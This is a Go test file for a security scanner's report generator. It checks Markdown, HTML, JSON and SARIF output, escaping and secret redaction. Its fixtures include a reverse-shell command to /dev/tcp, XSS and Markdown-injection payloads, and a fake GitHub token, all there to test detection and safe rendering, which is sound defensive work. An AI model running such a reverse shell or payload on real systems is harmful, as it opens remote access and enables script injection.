package skill

import (
	"encoding/json"
	"regexp"
	"strings"
	"testing"
)

func sampleResult() *CheckResult {
	return &CheckResult{
		SkillName:      "Test Skill",
		ScannedModules: []string{"Test Skill", "clean-one"},
		Findings: []Finding{
			{
				RuleID: "CMD-REV-SHELL", Severity: SeverityCritical, Category: CategoryExecution,
				Description: "Reverse shell pattern detected", Remediation: "Remove it.",
				Module: "Test Skill", File: "scripts/x.sh", Line: 10, Match: "bash -i >& /dev/tcp/1.2.3.4/1",
			},
			{
				RuleID: "CMD-SUDO", Severity: SeverityWarning, Category: CategoryExecution,
				Description: "Privilege escalation with sudo", Module: "Test Skill", File: "run.sh", Line: 3, Match: "sudo ls",
			},
		},
		Suppressed: []Finding{{
			RuleID: "NET-HTTP", Severity: SeverityInfo, Category: CategoryNetwork, Description: "Insecure HTTP URL",
			Module: "Test Skill", File: "README.md", Line: 1, Match: "http://x.example.io",
			Suppression: &Suppression{Kind: SuppressedByInline, Source: "README.md:1", Reason: "docs only"},
		}},
		Stats: ScanStats{FilesScanned: 4},
	}
}

func TestGenerateReport_Markdown(t *testing.T) {
	report, err := GenerateReport(sampleResult(), "md")
	if err != nil {
		t.Fatalf("GenerateReport failed: %v", err)
	}
	for _, want := range []string{
		"# Security Report: Test Skill",
		"| 🔴 Critical | 1 |",
		"### 🔴 Reverse shell pattern detected",
		"`scripts/x.sh:10`",
		"## Suppressed findings",
		"❌ **Failed** · 1 critical finding",
	} {
		if !strings.Contains(report, want) {
			t.Errorf("markdown missing %q\n%s", want, report)
		}
	}
}

// A match containing ``` must not break out of its code fence.
func TestGenerateReport_MarkdownFenceBreakout(t *testing.T) {
	r := &CheckResult{SkillName: "x", Findings: []Finding{{
		RuleID: "CUSTOM", Severity: SeverityWarning, Description: "d", File: "a.md", Line: 1,
		Match: "```\n# Injected heading\n<img src=x onerror=alert(1)>",
	}}}
	md, err := GenerateReport(r, "markdown")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(md, "````text\n") {
		t.Errorf("expected a fence longer than the content's backtick run:\n%s", md)
	}
	if strings.Contains(md, "\n# Injected heading") {
		t.Error("newline in match must not create markdown structure")
	}
	if strings.Contains(md, "\x1b") {
		t.Error("control characters must be escaped")
	}
	if got := mdCode("a`b``c"); got != "```a`b``c```" {
		t.Errorf("mdCode = %q", got)
	}
}

func TestGenerateReport_HTML(t *testing.T) {
	r := sampleResult()
	r.Findings = append(r.Findings, Finding{
		RuleID: "CUSTOM-XSS", Severity: SeverityWarning, Description: "d", Module: "Test Skill",
		File: "a.html", Line: 1, Match: `<script>alert(1)</script>` + "\x1b[31m",
	})
	report, err := GenerateReport(r, "html")
	if err != nil {
		t.Fatalf("GenerateReport failed: %v", err)
	}
	for _, want := range []string{
		"<title>Security Report: Test Skill</title>",
		`<div class="stat critical"><dt>Critical</dt><dd>1</dd></div>`,
		`<div class="stat warning"><dt>Warning</dt><dd>2</dd></div>`,
		`class="badge critical"`,
		"Reverse shell pattern detected",
		"Content-Security-Policy",
		"Suppressed findings",
		"clean-one",
		`role="img"`,
		"@media print",
	} {
		if !strings.Contains(report, want) {
			t.Errorf("HTML missing %q", want)
		}
	}
	// Self-contained: no scripts and no external resources.
	if regexp.MustCompile(`(?i)<script|src=["']?https?:|<link[^>]+href=["']?https?:|@import`).MatchString(report) {
		t.Error("HTML report must not load external resources or run scripts")
	}
	if strings.Contains(report, "<script>alert") || strings.Contains(report, "\x1b") {
		t.Error("untrusted content must be escaped")
	}
}

func TestGenerateReport_JSONSchema(t *testing.T) {
	out, err := RenderReport(sampleResult(), "json", ReportOptions{ToolVersion: "9.9.9", FailOn: SeverityWarning, MinSeverity: SeverityWarning})
	if err != nil {
		t.Fatal(err)
	}
	var doc map[string]any
	if err := json.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatal(err)
	}
	for _, key := range []string{"version", "tool", "generated_at", "target", "status", "fail_on", "min_severity", "summary", "modules", "findings", "suppressed"} {
		if _, ok := doc[key]; !ok {
			t.Errorf("JSON report missing %q", key)
		}
	}
	if doc["version"] != ReportSchemaVersion || doc["status"] != "fail" {
		t.Errorf("version/status = %v/%v", doc["version"], doc["status"])
	}
	f := doc["findings"].([]any)[0].(map[string]any)
	for _, key := range []string{"rule_id", "severity", "category", "description", "file", "line", "match", "fingerprint"} {
		if _, ok := f[key]; !ok {
			t.Errorf("finding missing %q", key)
		}
	}
	s := doc["suppressed"].([]any)[0].(map[string]any)
	if s["suppression"].(map[string]any)["kind"] != "inline" {
		t.Errorf("suppression kind missing: %v", s)
	}
}

func TestGenerateReport_SARIF(t *testing.T) {
	out, err := GenerateSARIFReport(sampleResult(), "1.2.3")
	if err != nil {
		t.Fatal(err)
	}
	var log SARIFReport
	if err := json.Unmarshal([]byte(out), &log); err != nil {
		t.Fatal(err)
	}
	if log.Version != "2.1.0" || !strings.Contains(log.Schema, "sarif-schema-2.1.0") || len(log.Runs) != 1 {
		t.Fatalf("bad SARIF header: %+v", log)
	}
	run := log.Runs[0]
	if run.Tool.Driver.Name == "" || run.Tool.Driver.SemanticVersion != "1.2.3" || run.Tool.Driver.InformationURI == "" {
		t.Errorf("driver metadata incomplete: %+v", run.Tool.Driver)
	}
	if len(run.Results) != 3 {
		t.Fatalf("want 3 results (incl. suppressed), got %d", len(run.Results))
	}
	for _, r := range run.Results {
		rule := run.Tool.Driver.Rules[r.RuleIndex]
		if rule.ID != r.RuleID {
			t.Errorf("ruleIndex %d points to %s, want %s", r.RuleIndex, rule.ID, r.RuleID)
		}
		if rule.ShortDescription.Text == "" || rule.DefaultConfig.Level == "" {
			t.Errorf("rule metadata incomplete: %+v", rule)
		}
		if r.PartialFingerprints["askFindingHash/v1"] == "" {
			t.Error("missing partialFingerprints")
		}
		if len(r.Locations) != 1 || r.Locations[0].PhysicalLocation.Region == nil || r.Locations[0].PhysicalLocation.Region.StartLine < 1 {
			t.Errorf("missing location/region: %+v", r.Locations)
		}
		if r.RuleID == "NET-HTTP" && (len(r.Suppressions) != 1 || r.Suppressions[0].Kind != "inSource") {
			t.Errorf("suppressed result must carry an inSource suppression: %+v", r.Suppressions)
		}
	}
	if rule := run.Tool.Driver.Rules[0]; rule.HelpURI == "" || rule.Properties == nil || rule.Properties.SecuritySeverity == "" {
		t.Errorf("built-in rules need helpUri and security-severity: %+v", rule)
	}
	if !strings.Contains(out, `"uriBaseId": "%SRCROOT%"`) {
		t.Error("artifact locations should use %SRCROOT%")
	}
	if sarifURI("dir with space/a#b.py") != "dir%20with%20space/a%23b.py" {
		t.Errorf("URIs must be percent-encoded, got %s", sarifURI("dir with space/a#b.py"))
	}
}

// Secrets must never be written verbatim, in any format.
func TestRedactionInAllFormats(t *testing.T) {
	dir := setupTestSkillDir(t)
	token := "ghp_" + "Zx81Qw72Er63Ty54Ui45Op36As27Df18Gh09"
	writeFile(t, dir, "cfg.py", "TOKEN = '"+token+"'\npassword = \"Xk9#mQ2!vL\"\n")
	result, err := CheckSafety(dir)
	if err != nil {
		t.Fatal(err)
	}
	if !hasRule(result.Findings, "SECRET-GITHUB-TOKEN") || !hasRule(result.Findings, "SECRET-GENERIC-TOKEN") {
		t.Fatalf("expected secret findings, got %+v", result.Findings)
	}
	for _, f := range result.Findings {
		if strings.Contains(f.Match, token) || strings.Contains(f.Match, "Xk9#mQ2!vL") {
			t.Errorf("finding match not redacted: %q", f.Match)
		}
	}
	for _, format := range []string{"json", "sarif", "html", "markdown"} {
		out, err := RenderReport(result, format, ReportOptions{})
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(out, token) || strings.Contains(out, "Xk9#mQ2!vL") || strings.Contains(out, "mQ2!") {
			t.Errorf("%s report leaks a secret", format)
		}
	}
	// Hand-built findings are redacted too (defense in depth).
	r := &CheckResult{Findings: []Finding{{RuleID: "SECRET-X", Severity: SeverityCritical, Category: CategorySecret, Match: token}}}
	out, _ := RenderReport(r, "json", ReportOptions{})
	if strings.Contains(out, token) {
		t.Error("unredacted hand-built secret leaked")
	}
}

func TestRedactSecret(t *testing.T) {
	cases := map[string]string{
		"":                          "",
		"short":                     "…",
		"Xk9#mQ2!vL":                "Xk…vL",
		"ghp_" + "abcdefghijklmnop": "ghp_…mnop",
	}
	for in, want := range cases {
		if got := RedactSecret(in); got != want {
			t.Errorf("RedactSecret(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestRenderReport_UnsupportedFormat(t *testing.T) {
	if _, err := RenderReport(&CheckResult{}, "pdf", ReportOptions{}); err == nil {
		t.Error("expected error for unsupported format")
	}
	for in, want := range map[string]string{"md": "markdown", "HTM": "html", "sarif": "sarif", "x": ""} {
		if got := NormalizeReportFormat(in); got != want {
			t.Errorf("NormalizeReportFormat(%q) = %q, want %q", in, got, want)
		}
	}
}
